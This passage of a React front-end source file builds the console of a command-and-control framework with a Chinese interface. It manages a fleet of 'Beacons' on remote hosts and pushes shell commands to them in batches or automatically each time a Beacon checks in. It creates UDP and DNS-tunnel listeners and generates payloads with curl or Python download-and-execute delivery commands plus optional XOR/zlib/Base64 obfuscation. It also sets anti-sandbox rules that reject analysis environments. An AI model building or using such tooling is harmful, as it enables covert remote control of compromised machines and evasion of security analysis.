      setCreatingGroup(false); setSelectedGroupId(''); setGroupName(''); setGroupBeaconIds([]); setGroupBatchText(''); setGroupMsg('分组已删除')
      if (groupFilter === selectedGroupId) setGroupFilter('all')
      await refresh()
    } catch (err) { setGroupMsg(err.message) }
  }
  const batchDispatchGroup = async () => {
    if (!selectedGroupId) { setGroupMsg('请先保存分组'); return }
    try {
      const result = await action('group.batch_dispatch', { group_id: selectedGroupId, tasks: autoTasksFromText(groupBatchText) })
      setGroupMsg(`已批量下发 ${result.created.length} 个任务${result.skipped.length ? `，跳过 ${result.skipped.length} 个离线 Beacon` : ''}`)
      await refresh()
    } catch (err) { setGroupMsg(err.message) }
  }
  const toggleGroupBeacon = (id) => setGroupBeaconIds(prev => prev.includes(id) ? prev.filter(item => item !== id) : [...prev, id])

  const updateGlobalRow = (index, value) => setGlobalRows(prev => prev.map((row, i) => i === index ? value : row))
  const addGlobalRow = () => setGlobalRows(prev => [...prev, ''])
  const removeGlobalRow = (index) => setGlobalRows(prev => prev.filter((_, i) => i !== index))
  const moveGlobalRow = (from, to) => {
    if (from === to || from < 0 || to < 0) return
    setGlobalRows(prev => {
      const copy = [...prev]
      const [item] = copy.splice(from, 1)
      copy.splice(to, 0, item)
      return copy
    })
  }
  const saveGlobalAuto = async () => {
    setGlobalMsg('')
    try {
      const saved = await action('auto.global.set', { tasks: autoTasksFromText(globalRows.join('\n')) })
      setGlobalMsg(`已保存 ${saved.tasks.length} 条全舰队自动命令，所有 Beacon 上线时执行`)
      await refresh()
    } catch (err) { setGlobalMsg(err.message) }
  }

  const reorderBeacon = async (sourceId, targetId) => {
    if (!sourceId || !targetId || sourceId === targetId) return
    const visibleIds = visibleBeacons.map(item => item.id)
    const sourceIndex = visibleIds.indexOf(sourceId)
    const targetIndex = visibleIds.indexOf(targetId)
    if (sourceIndex < 0 || targetIndex < 0) return
    const nextVisible = [...visibleIds]
    nextVisible.splice(sourceIndex, 1)
    nextVisible.splice(targetIndex, 0, sourceId)
    const allIds = beacons.filter(item => !item.stashed).map(item => item.id)
    const visibleSet = new Set(visibleIds)
    let pointer = 0
    const fullOrder = allIds.map(id => visibleSet.has(id) ? nextVisible[pointer++] : id)
    setFleetMsg('正在保存 Beacon 显示顺序…')
    try {
      await action('beacon.order.set', { beacon_ids: fullOrder })
      setFleetMsg('Beacon 显示顺序已保存')
      await refresh()
    } catch (err) { setFleetMsg(err.message) } finally {
      setDragBeaconId(''); setDragOverBeaconId('')
    }
  }

  const setStash = async (target, stashed) => {
    setFleetMsg('')
    try {
      await action('beacon.stash', { beacon_id: target.id, stashed })
      setFleetMsg(stashed ? `已收纳 ${target.hostname}` : `已恢复 ${target.hostname}`)
      await refresh()
    } catch (err) { setFleetMsg(err.message) }
  }
  const openNote = (target) => {
    setNoteTarget(target)
    setNoteText(target.note || '')
    setNoteError('')
  }
  const saveNote = async () => {
    if (!noteTarget) return
    setNoteBusy(true)
    try {
      await action('beacon.note', { beacon_id: noteTarget.id, note: noteText })
      setNoteTarget(null)
      await refresh()
    } catch (err) { setNoteError(err.message) } finally { setNoteBusy(false) }
  }

  return <div className="page" ref={pageRef} onScroll={onPageScroll}>
    <header className="page-head"><div><div className="eyebrow">BEACON FLEET / LOCAL CLIENT</div><h1>Beacon<span>_</span></h1><p>Beacon 舰队总控 · 心跳遥测 · 监听与载荷部署 · 插件化远程执行</p></div><button className="ghost" onClick={refresh}>刷新状态</button></header>
    <CockpitHud beacons={beacons} tasks={tasks} listeners={listeners} approvals={approvals} status={status} />
    <div className="metric-row">
      <div className="metric"><span>Beacon</span><strong>{visibleBeacons.length}</strong><small>{visibleBeacons.filter(b => b.status === 'online').length} online · {stashedBeacons.length} 收纳</small></div>
      <div className="metric"><span>监听器</span><strong>{status?.listeners ?? 0}</strong><small>协议插件</small></div>
      <div className="metric"><span>任务</span><strong>{tasks.length}</strong><small>{tasks.filter(t => t.status === 'queued' || t.status === 'dispatched').length} active</small></div>
      <div className="metric"><span>审批模式</span><strong className="small-value">{status?.approval_mode === 'per_action' ? '逐条审批' : '全部放行'}</strong><small>审计开启</small></div>
    </div>
    {fleetMsg && <Banner text={fleetMsg} />}
    <Panel title={showStashed ? '收纳区' : 'Beacon'} eyebrow={showStashed ? 'STASHED BEACONS' : 'FLEET'} right={<div className="quick-buttons"><select value={groupFilter} onChange={e => setGroupFilter(e.target.value)}><option value="all">全部 Beacon</option>{groups.map(group => <option key={group.id} value={group.id}>{group.name} ({group.beacon_ids?.length || 0})</option>)}</select><button className={showStashed ? 'primary' : 'ghost'} onClick={() => setShowStashed(v => !v)}>{showStashed ? '返回 Beacon' : `收纳区 ${stashedBeacons.length}`}</button></div>} className="beacon-table">
      {showStashed ? <div className="stashed-roster">
        <div className="stashed-head"><span>收纳区</span><small>{stashedBeacons.length} BEACONS</small></div>
        <div className="table">
          <div className="tr th"><span>主机</span><span>Beacon ID</span><span>用户名</span><span>回连IP</span><span>平台</span><span>协议</span><span>心跳间隔</span><span>状态</span><span>首次上线</span><span>最后心跳</span><span>操作</span></div>
          {stashedBeacons.map(b => <div className="tr beac-row" key={b.id} role="button" tabIndex={0} onClick={() => openBeacon(b.id)} onKeyDown={e => e.key === 'Enter' && openBeacon(b.id)}>
            <span className="host-cell"><span className="host-line"><span>{b.hostname}</span></span>{b.note && <small>{b.note}</small>}</span>
            <span className="mono beacon-id" title={b.id}>{b.id}</span><span>{b.username || '—'}</span><span className="mono">{b.remote_ip || b.client_ip || '—'}</span><span>{b.platform}</span><span>{b.protocol}</span>
            <span className="mono">{b.heartbeat_interval != null ? `${Math.round(b.heartbeat_interval)}s` : '—'}</span>
            <span><Status status={b.status} /></span><span className="mono" title={b.first_seen || ''}>{b.first_seen?.slice(0,16) || '—'}</span><span className="mono" title={b.last_seen || ''}>{heartbeatAgo(b.last_seen)}</span>
            <span className="row-actions"><button className="link" onClick={e => { e.stopPropagation(); openNote(b) }}>备注</button><button className="link" onClick={e => { e.stopPropagation(); setStash(b, false) }}>恢复</button></span>
          </div>)}
          {!stashedBeacons.length && <div className="empty">收纳区为空</div>}
        </div>
      </div> : <div className="table">
        <div className="tr th"><span>主机</span><span>Beacon ID</span><span>用户名</span><span>回连IP</span><span>平台</span><span>协议</span><span>心跳间隔</span><span>状态</span><span>首次上线</span><span>最后心跳</span><span>操作</span></div>
        {visibleBeacons.map(b => <div className={`tr beac-row ${dragOverBeaconId === b.id ? 'drag-over' : ''}`} key={b.id} role="button" tabIndex={0} draggable onClick={() => openBeacon(b.id)} onKeyDown={e => e.key === 'Enter' && openBeacon(b.id)} onDragStart={e => { setDragBeaconId(b.id); e.dataTransfer.effectAllowed = 'move' }} onDragOver={e => { if (dragBeaconId) { e.preventDefault(); setDragOverBeaconId(b.id) } }} onDragLeave={() => setDragOverBeaconId('')} onDrop={e => { e.preventDefault(); if (dragBeaconId) reorderBeacon(dragBeaconId, b.id) }} onDragEnd={() => { setDragBeaconId(''); setDragOverBeaconId('') }}>
          <span className="host-cell"><span className="host-line"><span className="beacon-drag-handle" title="拖动调整显示顺序">⋮⋮</span><span>{b.hostname}</span></span>{b.note && <small>{b.note}</small>}</span>
          <span className="mono beacon-id" title={b.id}>{b.id}</span><span>{b.username || '—'}</span><span className="mono">{b.remote_ip || b.client_ip || '—'}</span><span>{b.platform}</span><span>{b.protocol}</span>
          <span className="mono">{b.heartbeat_interval != null ? `${Math.round(b.heartbeat_interval)}s` : '—'}</span>
          <span><Status status={b.status} /></span><span className="mono" title={b.first_seen || ''}>{b.first_seen?.slice(0,16) || '—'}</span><span className="mono" title={b.last_seen || ''}>{heartbeatAgo(b.last_seen)}</span>
          <span className="row-actions"><button className="link" onClick={e => { e.stopPropagation(); openNote(b) }}>备注</button><button className="link" onClick={e => { e.stopPropagation(); setStash(b, true) }}>收纳</button></span>
        </div>)}
        {!visibleBeacons.length && <div className="empty">当前分组没有 Beacon。</div>}
      </div>}
    </Panel>

    <div className="beacon-admin-grid">
      <Panel title="分组管理" eyebrow="BEACON GROUPS">
        <div className="group-manager-inline">
          <div className="group-sidebar">
            <button className="primary" onClick={startNewGroup}>＋ 新建分组</button>
            <div className="group-list">{groups.map(group => { const members = (group.beacon_ids || []).map(id => beacons.find(item => item.id === id)).filter(Boolean); const userNames = [...new Set(members.map(item => item.username).filter(Boolean))]; return <button key={group.id} className={`group-row ${selectedGroupId === group.id ? 'active' : ''}`} title={members.map(item => `${item.hostname} (${item.username || '—'})`).join('\n')} onClick={() => loadGroupEditor(group)}><strong>{group.name}</strong><small>{group.beacon_ids?.length || 0} Beacons · {(group.batch_tasks || group.auto_tasks || []).length} Batch</small>{userNames.length > 0 && <small className="group-users">用户：{userNames.join(', ')}</small>}</button> })}{!groups.length && <div className="empty">还没有分组</div>}</div>
          </div>
          <div className="group-editor">
            <label className="group-field">分组名称<input value={groupName} onChange={e => setGroupName(e.target.value)} placeholder="例如：生产区 / DMZ / 财务终端" /></label>
            <div className="group-field"><span>加入分组的 Beacon</span><div className="group-beacon-picker">{beacons.filter(beacon => !beacon.stashed).map(beacon => <label key={beacon.id}><input type="checkbox" checked={groupBeaconIds.includes(beacon.id)} onChange={() => toggleGroupBeacon(beacon.id)} /><span className="group-beacon-label"><strong>{beacon.hostname}</strong><em>{beacon.note || '无备注'}</em></span><small>用户名：{beacon.username || '—'} · {beacon.platform} · {beacon.status}</small></label>)}</div>{groupBeaconIds.length > 0 && <div className="group-selected-beacons"><div className="eyebrow">CURRENT MEMBERS / 当前成员</div><div className="table group-member-table"><div className="tr th"><span>主机</span><span>Beacon ID</span><span>用户名</span><span>回连 IP</span><span>平台</span><span>状态</span></div>{groupBeaconIds.map(id => { const item = beacons.find(beacon => beacon.id === id); return item ? <div className="tr" key={id}><span>{item.hostname}</span><span className="mono beacon-id" title={item.id}>{item.id}</span><span><strong>{item.username || '—'}</strong></span><span className="mono">{item.remote_ip || item.client_ip || '—'}</span><span>{item.platform}</span><span><Status status={item.status} /></span></div> : null })}</div></div>}</div>
            <label className="group-field">批量下发命令（每行一条）<textarea value={groupBatchText} onChange={e => setGroupBatchText(e.target.value)} placeholder={"pwd\nls /tmp\nwhoami"} /></label>
            <div className="hint">分组只负责成员管理和手动批量下发；所有 Beacon 的自动命令在右侧统一设置。</div>
            {groupMsg && <div className="banner info">{groupMsg}</div>}
            <div className="modal-actions"><button className="ghost danger" onClick={deleteGroup} disabled={!selectedGroupId}>删除分组</button><button className="ghost" onClick={batchDispatchGroup} disabled={!selectedGroupId}>批量下发</button><button className="primary" onClick={saveGroup}>保存分组</button></div>
          </div>
        </div>
      </Panel>

      <Panel title="自动命令管理" eyebrow="GLOBAL AUTO / ALL BEACONS" right={<span className="micro">ALL BEACONS</span>}>
        <div className="global-auto-editor">
          <div className="hint">默认对所有 Beacon 生效，不看分组。任何 Beacon 重新上线时都会按这里的顺序串行执行。</div>
          <div className="global-auto-list">
            {globalRows.map((row, index) => <div className={`global-auto-row ${dragIndex === index ? 'dragging' : ''}`} key={`global-${index}`} draggable onDragStart={() => setDragIndex(index)} onDragEnd={() => setDragIndex(-1)} onDragOver={e => e.preventDefault()} onDrop={() => { moveGlobalRow(dragIndex, index); setDragIndex(-1) }}>
              <span className="drag-handle" title="上下拖动排序">⋮⋮</span>
              <input value={row} onChange={e => updateGlobalRow(index, e.target.value)} placeholder="例如：pwd、ls /tmp、exec id" />
              <button className="ghost" onClick={() => moveGlobalRow(index, Math.max(0, index - 1))} disabled={index === 0}>↑</button>
              <button className="ghost" onClick={() => moveGlobalRow(index, Math.min(globalRows.length - 1, index + 1))} disabled={index === globalRows.length - 1}>↓</button>
              <button className="ghost danger" onClick={() => removeGlobalRow(index)}>×</button>
            </div>)}
            {!globalRows.length && <div className="empty">还没有全舰队自动命令</div>}
          </div>
          <div className="modal-actions"><button className="ghost" onClick={addGlobalRow}>＋ 添加命令</button><button className="primary" onClick={saveGlobalAuto}>保存自动命令</button></div>
          {globalMsg && <div className="banner info">{globalMsg}</div>}
        </div>
      </Panel>
    </div>

    {noteTarget && <div className="modal-back"><div className="modal beacon-note-modal"><div className="modal-head"><div><div className="eyebrow">BEACON NOTE</div><h2>{noteTarget.hostname}</h2><p className="micro">{noteTarget.id}</p></div><button className="ghost" onClick={() => setNoteTarget(null)}>关闭</button></div><div className="note-modal-body">{noteError && <div className="banner error">{noteError}</div>}<textarea value={noteText} onChange={e => setNoteText(e.target.value)} placeholder="记录这个 Beacon 是什么主机、什么业务、什么用途、注意事项……" autoFocus /></div><div className="modal-actions"><button className="ghost" onClick={() => setNoteTarget(null)}>取消</button><button className="primary" onClick={saveNote} disabled={noteBusy}>{noteBusy ? '保存中…' : '保存备注'}</button></div></div></div>}
  </div>
}

function Deployment({ protocols, listeners, refresh }) {
  return <div className="page deployment-page">
    <header className="page-head"><div><div className="eyebrow">DEPLOYMENT BAY</div><h1>监听与载荷<span>_</span></h1><p>监听器和载荷工坊集中在一个部署页面中，完成从传输入口到 Beacon 载荷生成的完整链路。</p></div></header>
    <div className="deploy-stack">
      <Listeners protocols={protocols} listeners={listeners} refresh={refresh} embedded />
      <Payloads listeners={listeners} embedded />
      <Onboarding embedded />
    </div>
  </div>
}

function Listeners({ protocols, listeners, refresh, embedded = false }) {
  const [confirm, confirmModal] = useConfirm()
  const [form, setForm] = useState({ protocol: 'udp', host: '0.0.0.0', port: 19000, public_host: '', dns_domain: '', dns_resolver: '', dns_resolver_port: 53 })
  const [msg, setMsg] = useState('')
  const create = async (e) => {
    e.preventDefault()
    try { await action('listener.create', { protocol: form.protocol, host: form.host, port: Number(form.port), public_host: form.public_host, options: form.protocol === 'dns' ? { dns_domain: form.dns_domain.trim(), dns_resolver: form.dns_resolver.trim(), dns_resolver_port: Number(form.dns_resolver_port || 53) } : {} }); setMsg('监听器已创建'); await refresh() } catch (err) { setMsg(err.message) }
  }
  const generateTls = async () => {
    setMsg('')
    try {
      const result = await action('tls.self_signed', { common_name: 'localhost' })
      setMsg(`HTTPS 证书已生成 · ${result.cert} · SHA256 ${String(result.fingerprint_sha256 || '').slice(0, 16)}…`)
    } catch (err) { setMsg(err.message) }
  }

  const stop = async (id) => { try { await action('listener.stop', { listener_id: id }); await refresh() } catch (err) { setMsg(err.message) } }
  const start = async (id) => { try { await action('listener.start', { listener_id: id }); setMsg('监听器已启动'); await refresh() } catch (err) { setMsg(err.message) } }
  const restart = async (id) => { try { await action('listener.restart', { listener_id: id }); setMsg('监听器已重启'); await refresh() } catch (err) { setMsg(err.message) } }
  const remove = async (id) => {
    if (!(await confirm('确认移除该监听器？'))) return
    try { await action('listener.remove', { listener_id: id }); setMsg('监听器已移除'); await refresh() } catch (err) { setMsg(err.message) }
  }
  const body = <><div className="two-col narrow-left">
    <Panel title="创建监听器" eyebrow="LISTENER FACTORY">
      <form className="form" onSubmit={create}>
        <label>协议<select value={form.protocol} onChange={e => setForm({ ...form, protocol: e.target.value })}>{protocols.filter(p => !p.disabled).map(p => <option key={p.protocol} value={p.protocol}>{p.protocol} — {p.name}</option>)}</select></label>
        <label>绑定地址<input value={form.host} onChange={e => setForm({ ...form, host: e.target.value })} /></label>
        <label>绑定端口<input type="number" value={form.port} onChange={e => setForm({ ...form, port: e.target.value })} /></label>
        <label>公网 / 回连地址<input value={form.public_host} onChange={e => setForm({ ...form, public_host: e.target.value })} placeholder="留空自动检测本机 IP" /></label>
        {form.protocol === 'dns' && <><label>DNS 域名<input value={form.dns_domain} onChange={e => setForm({ ...form, dns_domain: e.target.value })} placeholder="例如 tunnel.example.com" /></label><label>客户端 DNS 解析器（可选）<input value={form.dns_resolver} onChange={e => setForm({ ...form, dns_resolver: e.target.value })} placeholder="留空使用系统 resolv.conf" /></label><label>DNS 解析器端口<input type="number" value={form.dns_resolver_port} onChange={e => setForm({ ...form, dns_resolver_port: e.target.value })} /></label></>}
        <div className="quick-buttons"><button className="primary">创建监听器</button><button type="button" className="ghost" onClick={generateTls}>生成 HTTPS 自签名证书</button></div>
      </form>
    </Panel>
    <Panel title="已创建监听器" eyebrow="ACTIVE">
      <div className="table">
        <div className="tr th"><span>协议</span><span>绑定 → 回连</span><span>端口</span><span>状态</span><span>操作</span></div>
        {listeners.map(l => <div className="tr" key={l.id}><span>{l.protocol}{l.options?.dns_domain ? ` · ${l.options.dns_domain}` : ''}</span><span>{l.host} → {l.public_host}</span><span>{l.port}</span><span><Status status={l.status} /></span><span className="quick-buttons">{['stopped', 'failed'].includes(l.status) ? <button className="link" onClick={() => start(l.id)}>启动</button> : <><button className="link" onClick={() => restart(l.id)}>重启</button><button className="link danger" onClick={() => stop(l.id)}>停止</button></>}<button className="link danger" onClick={() => remove(l.id)}>移除</button></span></div>)}
        {!listeners.length && <div className="empty">暂无监听器</div>}
      </div>
    </Panel>
  </div>{confirmModal}</>
  if (embedded) return <section className="overview-module"><div className="overview-module-head"><div><div className="eyebrow">TRANSPORT PLUGINS</div><h2>监听器</h2></div></div>{msg && <Banner text={msg} />}{body}</section>
  return <div className="page"><header className="page-head"><div><div className="eyebrow">TRANSPORT PLUGINS</div><h1>监听器</h1><p>协议插件创建监听器；协议与端口独立配置。</p></div></header>{msg && <Banner text={msg} />}{body}</div>
}

function Onboarding({ embedded = false }) {
  const [rules, setRules] = useState([])
  const [verifierPlugins, setVerifierPlugins] = useState([])
  const [msg, setMsg] = useState('')
  const [busy, setBusy] = useState(false)
  const emptyRule = { id: '', name: '', plugin: '', allow_pattern: '', deny_pattern: '', threshold_operator: '>=', threshold_value: '', enabled: true }
  const [draft, setDraft] = useState(emptyRule)
  const load = useCallback(async () => {
    try {
      const [r, plugins] = await Promise.all([action('onboard.rules.list'), action('plugin.list', { kind: 'server' })])
      const onboardingPlugins = (plugins || []).filter(p => (p.manifest || {}).onboarding)
      setRules(r || [])
      setVerifierPlugins(onboardingPlugins)
      setDraft(prev => ({ ...prev, plugin: prev.plugin || onboardingPlugins[0]?.name || '' }))
    } catch (err) { setMsg(err.message) }
  }, [])
  useEffect(() => { load() }, [load])
  const editRule = (rule) => setDraft({ ...emptyRule, ...rule, threshold_operator: rule.threshold_operator || '>=', threshold_value: rule.threshold_value ?? rule.min_value ?? '' })
  const resetRule = () => setDraft(emptyRule)
  const saveRule = async () => {
    if (!draft.name.trim()) { setMsg('请填写规则名称'); return }
    setBusy(true); setMsg('')
    try {
      const payload = {
        name: draft.name.trim(), plugin: draft.plugin,
        allow_pattern: draft.allow_pattern || '', deny_pattern: draft.deny_pattern || '',
        threshold_operator: draft.threshold_operator || '>=',
        threshold_value: draft.threshold_value === '' ? '' : Number(draft.threshold_value),
        enabled: !!draft.enabled,
      }
      if (draft.id) await action('onboard.rules.update', { rule_id: draft.id, ...payload })
      else await action('onboard.rules.add', payload)
      setMsg(draft.id ? '校验规则已更新' : '校验规则已添加'); resetRule(); await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const deleteRule = async (id) => {
    try { await action('onboard.rules.delete', { rule_id: id }); if (draft.id === id) resetRule(); setMsg('校验规则已删除'); await load() }
    catch (err) { setMsg(err.message) }
  }
  const toggleRule = async (rule) => {
    try {
      await action('onboard.rules.update', { rule_id: rule.id, enabled: !rule.enabled })
      setMsg(rule.enabled ? '校验规则已停止' : '校验规则已启用')
      await load()
    } catch (err) { setMsg(err.message) }
  }
  const pluginName = (name) => verifierPlugins.find(p => p.name === name)?.display_name || name || '—'
  const body = <div className="two-col narrow-left">
    <Panel title="添加校验规则" eyebrow="ONBOARDING RULE BUILDER">
      <div className="form">
        <label>规则名称<input value={draft.name} onChange={e => setDraft({ ...draft, name: e.target.value })} placeholder="例如：沙箱环境限制" /></label>
        <label>校验插件<select value={draft.plugin} onChange={e => setDraft({ ...draft, plugin: e.target.value })}>
          {verifierPlugins.map(p => <option value={p.name} key={p.name}>{p.display_name || p.name}</option>)}
        </select></label>
        <label>允许正则（命中才允许，留空不限制）<textarea value={draft.allow_pattern} onChange={e => setDraft({ ...draft, allow_pattern: e.target.value })} placeholder="例如 ^192\\.168\\. 或 production" /></label>
        <label>拒绝正则（命中直接拒绝，留空不限制）<textarea value={draft.deny_pattern} onChange={e => setDraft({ ...draft, deny_pattern: e.target.value })} placeholder="例如 (?i)/(sandbox|sample|analysis)" /></label>
        <label>数值阈值（可选）
          <div className="threshold-row">
            <select value={draft.threshold_operator} onChange={e => setDraft({ ...draft, threshold_operator: e.target.value })}>
              <option value=">">大于 &gt;</option><option value=">=">大于等于 ≥</option>
              <option value="<">小于 &lt;</option><option value="<=">小于等于 ≤</option>
              <option value="==">等于 =</option><option value="!=">不等于 ≠</option>
            </select>
            <input type="number" value={draft.threshold_value} onChange={e => setDraft({ ...draft, threshold_value: e.target.value })} placeholder="例如 2 / 1024 / 300" />
          </div>
        </label>
        <div className="modal-actions"><button className="ghost" onClick={resetRule}>清空</button><button className="primary" onClick={saveRule} disabled={busy}>{draft.id ? '保存修改' : '添加上线校验规则'}</button></div>
      </div>
    </Panel>
    <Panel title="当前规则" eyebrow="ACTIVE PLUGIN RULES" right={<button className="ghost" onClick={load}>刷新规则</button>}>
      {msg && <Banner text={msg} />}
      <div className="table">
        <div className="tr th"><span>名称</span><span>校验插件</span><span>允许 / 拒绝</span><span>状态</span><span>操作</span></div>
        {rules.map(rule => <div className="tr" key={rule.id}>
          <span>{rule.name}</span>
          <span className="mono">{pluginName(rule.plugin)}</span>
          <span className="mono">允许：{(rule.allow_pattern || '—').slice(0, 52)}<br />拒绝：{(rule.deny_pattern || '—').slice(0, 52)}{rule.threshold_value !== undefined && rule.threshold_value !== '' ? <><br />阈值：{rule.threshold_operator || '>='} {rule.threshold_value}</> : null}</span>
          <span><Status status={rule.enabled ? 'online' : 'stopped'} /></span>
          <span className="quick-buttons"><button className="link" onClick={() => editRule(rule)}>编辑</button><button className="link" onClick={() => toggleRule(rule)}>{rule.enabled ? '停止' : '启用'}</button><button className="link danger" onClick={() => deleteRule(rule.id)}>删除</button></span>
        </div>)}
        {!rules.length && <div className="empty">没有校验规则；注册仍会执行空探针并进入 verify 阶段，随后下发 id/token，再由 online 下发正式载荷。</div>}
      </div>
    </Panel>
  </div>
  if (embedded) return <section className="overview-module"><div className="overview-module-head"><div><div className="eyebrow">ONLINE VERIFICATION PLUGIN</div><h2>上线校验</h2></div></div>{body}</section>
  return <div className="page onboarding-page"><header className="page-head"><div><div className="eyebrow">ONLINE VERIFICATION PLUGIN</div><h1>上线校验<span>_</span></h1><p>注册载荷上线前执行动态反沙箱与运行环境校验。</p></div><button className="ghost" onClick={load}>刷新</button></header>{body}</div>
}

function Payloads({ listeners, embedded = false }) {
  const [listenerId, setListenerId] = useState(listeners[0]?.id || '')
  const [payloadType, setPayloadType] = useState('registration')
  const [maxInstances, setMaxInstances] = useState(3)
  const [name, setName] = useState('注册载荷')
  const [ttlSeconds, setTtlSeconds] = useState(0)
  const [connectHost, setConnectHost] = useState('')
  const [opts, setOpts] = useState({ fast_interval: 5, slow_interval: 30, finish_delay: 5, jitter: 0.2, max_concurrent_tasks: 8, fallback_after_seconds: 300 })
  const [generated, setGenerated] = useState(null)
  const [obfBusy, setObfBusy] = useState('')
  const [msg, setMsg] = useState('')
  const [dataPlane, setDataPlane] = useState({ status: 'stopped', public_url: '', error: '' })
  const loadDataPlane = useCallback(async () => {
    try { setDataPlane(await action('data_plane.get')) } catch { /* status is also checked by the server */ }
  }, [])
  useEffect(() => { loadDataPlane(); const id = setInterval(loadDataPlane, 4000); return () => clearInterval(id) }, [loadDataPlane])
  useEffect(() => { if (!listenerId && listeners[0]) setListenerId(listeners[0].id) }, [listeners, listenerId])
  const generate = async (e) => {
    e.preventDefault()
    if (dataPlane.status !== 'listening') { setMsg('数据面监听服务未开启，请先在文件管理最下方开启监听'); return }
    try {
      const base = { name, ttl_seconds: Number(ttlSeconds || 0), public_host: connectHost.trim(), public_url: dataPlane.public_url || `http://${window.location.hostname}:${dataPlane.port || 61325}`, ...opts }
      let p
      if (payloadType === 'registration') p = await action('payload.generate_registration', { ...base, listener_id: listenerId, max_instances: Number(maxInstances || 3) })
      else p = await action('payload.generate_onetime', { ...base, listener_id: listenerId })
      setGenerated(p)
      setMsg(payloadType === 'registration' ? '注册载荷已生成；目标首次运行会进行身份注册和上线校验。' : '一次性身份载荷已生成；身份牌只能成功上线一次。')
    } catch (err) { setMsg(err.message) }
  }
  const toggleObfuscation = async (method) => {
    if (!generated || obfBusy) return
    const currentlyEnabled = !!generated.obfuscated_methods?.[method]
    setObfBusy(method); setMsg('')
    try {
      const updated = await action('payload.obfuscate', { payload_id: generated.id, method, enabled: !currentlyEnabled })
      setGenerated(updated)
      const labels = { direct_echo: '直接 Echo', short_downloader: '短 Python 下载器', curl: 'Curl 下载执行' }
      setMsg(`${labels[method] || method}：${!currentlyEnabled ? '已开启独立混淆模式' : '已恢复原始命令'}`)
    } catch (err) { setMsg(err.message) } finally { setObfBusy('') }
  }
  const body = <div className="two-col narrow-left">
    <Panel title="生成载荷" eyebrow="BUILD">
      <form className="form" onSubmit={generate}>
        <label>载荷类型<select value={payloadType} onChange={e => { setPayloadType(e.target.value); setName(e.target.value === 'registration' ? '注册载荷' : '一次性身份载荷') }}><option value="registration">注册载荷（动态身份）</option><option value="onetime">一次性身份载荷（只能上线一次）</option></select></label>
        <label>正式载荷监听器<select value={listenerId} onChange={e => setListenerId(e.target.value)}>{listeners.map(l => <option value={l.id} key={l.id}>{l.protocol} / {l.public_host}:{l.port}</option>)}</select></label>
        {payloadType === 'registration' && <><label>最多注册实例数<input type="number" min="1" max="4294967295" value={maxInstances} onChange={e => setMaxInstances(e.target.value)} /></label><div className="hint">填写 1 到 4294967295 的正整数，不再提供无限注册选项。</div></>}
        <label>名称<input value={name} onChange={e => setName(e.target.value)} /></label>
        <label>Payload 有效期(秒，0=无限)<input type="number" min="0" value={ttlSeconds} onChange={e => setTtlSeconds(e.target.value)} /></label>
        <label>回连 IP / 域名（可选，留空使用监听器地址）<input value={connectHost} onChange={e => setConnectHost(e.target.value)} placeholder="例如 192.168.1.10 或 c2.example.com" /></label>
        <div className="payload-options">
          <label>快速回连(s)<input type="number" step="0.5" value={opts.fast_interval} onChange={e => setOpts({ ...opts, fast_interval: e.target.value })} /></label>
          <label>缓慢回连(s)<input type="number" step="1" value={opts.slow_interval} onChange={e => setOpts({ ...opts, slow_interval: e.target.value })} title="空闲时的最大回连间隔，也决定任务最长等待时间" /></label>
          <label>聚合窗口(s)<input type="number" step="0.5" value={opts.finish_delay} onChange={e => setOpts({ ...opts, finish_delay: e.target.value })} /></label>
          <label>抖动比例<input type="number" step="0.05" min="0" max="0.9" value={opts.jitter} onChange={e => setOpts({ ...opts, jitter: e.target.value })} /></label>
          <label>最大并发<input type="number" step="1" min="1" max="64" value={opts.max_concurrent_tasks} onChange={e => setOpts({ ...opts, max_concurrent_tasks: e.target.value })} /></label>
          <label title="升级协议后持续断联超过该时间，自动回退到升级前的协议">断联回退(s)<input type="number" step="1" min="5" value={opts.fallback_after_seconds} onChange={e => setOpts({ ...opts, fallback_after_seconds: e.target.value })} /></label>
        </div>
        <div className={`hint ${dataPlane.status === 'listening' ? '' : 'warn'}`}>数据面：{String(dataPlane.status || 'stopped').toUpperCase()}{dataPlane.public_url ? ` · ${dataPlane.public_url}` : ''}。载荷下载 /p、文件上传 /u、文件下载 /d 共用此端口；未开启时不能生成载荷。</div>
        <button className="primary" disabled={!listenerId || dataPlane.status !== 'listening'}>{payloadType === 'registration' ? '生成注册载荷' : '生成一次性身份载荷'}</button>
      </form>
    </Panel>
    <Panel title={generated ? generated.name : '投递方式'} eyebrow="DELIVERY">
      {!generated ? <div className="empty">生成载荷后在此显示投递方式。历史载荷不会出现在列表中。</div> : <div className="delivery">
        <div className="meta-grid"><div><span>Beacon</span><code>{generated.beacon_id}</code></div><div><span>协议</span><strong>{generated.protocol}</strong></div><div><span>大小</span><strong>{generated.size} B</strong></div><div><span>混淆状态</span><strong>已混淆 {Object.values(generated.obfuscated_methods || {}).filter(Boolean).length}/3 种投递</strong></div><div><span>下载</span><a className="link" href={generated.download_url}>payload.py</a></div><div><span>快端 / 慢端</span><strong>{generated.settings?.fast_interval}s / {generated.settings?.slow_interval}s</strong></div><div><span>抖动 / 聚合</span><strong>{generated.settings?.jitter} / {generated.settings?.finish_delay}s</strong></div><div><span>最大并发</span><strong>{generated.settings?.max_concurrent_tasks}</strong></div></div>
        {['direct_echo', 'short_downloader', 'curl'].map(k => { const rowObf = !!generated.obfuscated_methods?.[k]; return <div className={`delivery-box ${rowObf ? 'obfuscated' : ''}`} key={k}><div className="subhead"><span>{k === 'direct_echo' ? '直接 Echo' : k === 'curl' ? 'Curl 下载执行' : '短 Python 下载器'}</span><div className="quick-buttons"><button className={rowObf ? 'link danger' : 'link'} onClick={() => toggleObfuscation(k)} disabled={!!obfBusy} title="只对当前投递方式切换随机 XOR + zlib + Base64 混淆，不影响另外两种投递命令">{obfBusy === k ? '处理中…' : rowObf ? '关闭混淆' : '混淆模式'}</button><CopyButton text={generated.methods?.[k] || ''}>复制命令</CopyButton></div></div><pre>{generated.methods?.[k]}</pre></div> })}
      </div>}
    </Panel>
  </div>
  if (embedded) return <section className="overview-module"><div className="overview-module-head"><div><div className="eyebrow">SINGLE STAGE PAYLOAD</div><h2>载荷工坊</h2></div></div>{msg && <Banner text={msg} />}{body}</section>
  return <div className="page"><header className="page-head"><div><div className="eyebrow">SINGLE STAGE PAYLOAD</div><h1>载荷工坊</h1><p>先监听器，后载荷。载荷不保存历史；服务端重启后需重新生成。</p></div></header>{msg && <Banner text={msg} />}{body}</div>
}

function parseCommandLine(line) {
  const tokens = []
  let buf = ''
  let quote = null
  let escaped = false
  let started = false
  for (let i = 0; i < line.length; i++) {
    const ch = line[i]
